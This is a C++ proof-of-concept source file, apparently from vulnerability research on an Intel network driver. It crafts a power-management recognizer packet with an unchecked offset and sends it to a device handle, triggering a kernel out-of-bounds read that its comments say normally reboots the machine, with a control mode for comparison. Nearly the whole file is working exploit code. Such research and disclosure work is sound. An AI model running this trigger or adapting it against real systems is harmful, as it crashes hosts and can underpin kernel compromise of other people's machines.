// RECOGNIZER_RIFT: an unchecked PM recognizer offset reaches a kernel OOB read.
// --control performs a valid add/remove; --trigger is crash-capable.
#include "../common/intelpro.hpp"

#include <cwchar>

int wmain(int argc, wchar_t** argv) {
    const bool control = argc == 3 && std::wcscmp(argv[1], L"--control") == 0;
    const bool trigger = argc == 3 && std::wcscmp(argv[1], L"--trigger") == 0;
    if (!control && !trigger) {
        std::puts("usage: recognizer_rift.exe --control|--trigger <device-path>");
        return 2;
    }
    if (!intelpro::require_medium()) return 3;
    HANDLE device = intelpro::open_device(argv[2]);
    if (device == INVALID_HANDLE_VALUE) return 4;

    constexpr DWORD test_id = 0x1211;
    std::vector<BYTE> p(0xb0);
    p[0] = 0x80;  // PM object type
    p[1] = 1;     // revision
    intelpro::write<WORD>(p, 2, 0xb0);
    intelpro::write<DWORD>(p, 0x0c, 1);       // protocol type
    intelpro::write<DWORD>(p, 0x20, 0x3f);    // recognizer descriptor
    intelpro::write<DWORD>(p, 0x94, test_id);
    intelpro::write<DWORD>(p, 0xa0, 0x20);    // parameter offset
    intelpro::write<DWORD>(p, 0xa4, 4);       // selector/count
    intelpro::write<DWORD>(p, 0xa8, trigger ? 0xffffffffu : 0u);
    intelpro::write<DWORD>(p, 0xac, 0);       // declared pattern length

    std::printf("CASE|%s|recognizer_offset=0x%08lx\n",
                control ? "control" : "trigger",
                intelpro::read<DWORD>(p, 0xa8));
    std::fflush(stdout);
    const auto add = intelpro::set(device, 0xfd01010a, p);
    intelpro::print_result("ADD_RETURN", add);

    // The control must remove its own test record. A trigger normally reboots
    // before this line; if it returns, remove the same ID to avoid residue.
    std::vector<BYTE> id(4);
    intelpro::write<DWORD>(id, 0, test_id);
    const auto remove = intelpro::set(device, 0xfd01010b, id);
    intelpro::print_result("REMOVE_RETURN", remove);
    CloseHandle(device);
    return control ? ((add.ok && add.status == 0 &&
                       remove.ok && remove.status == 0) ? 0 : 5) : 6;
}
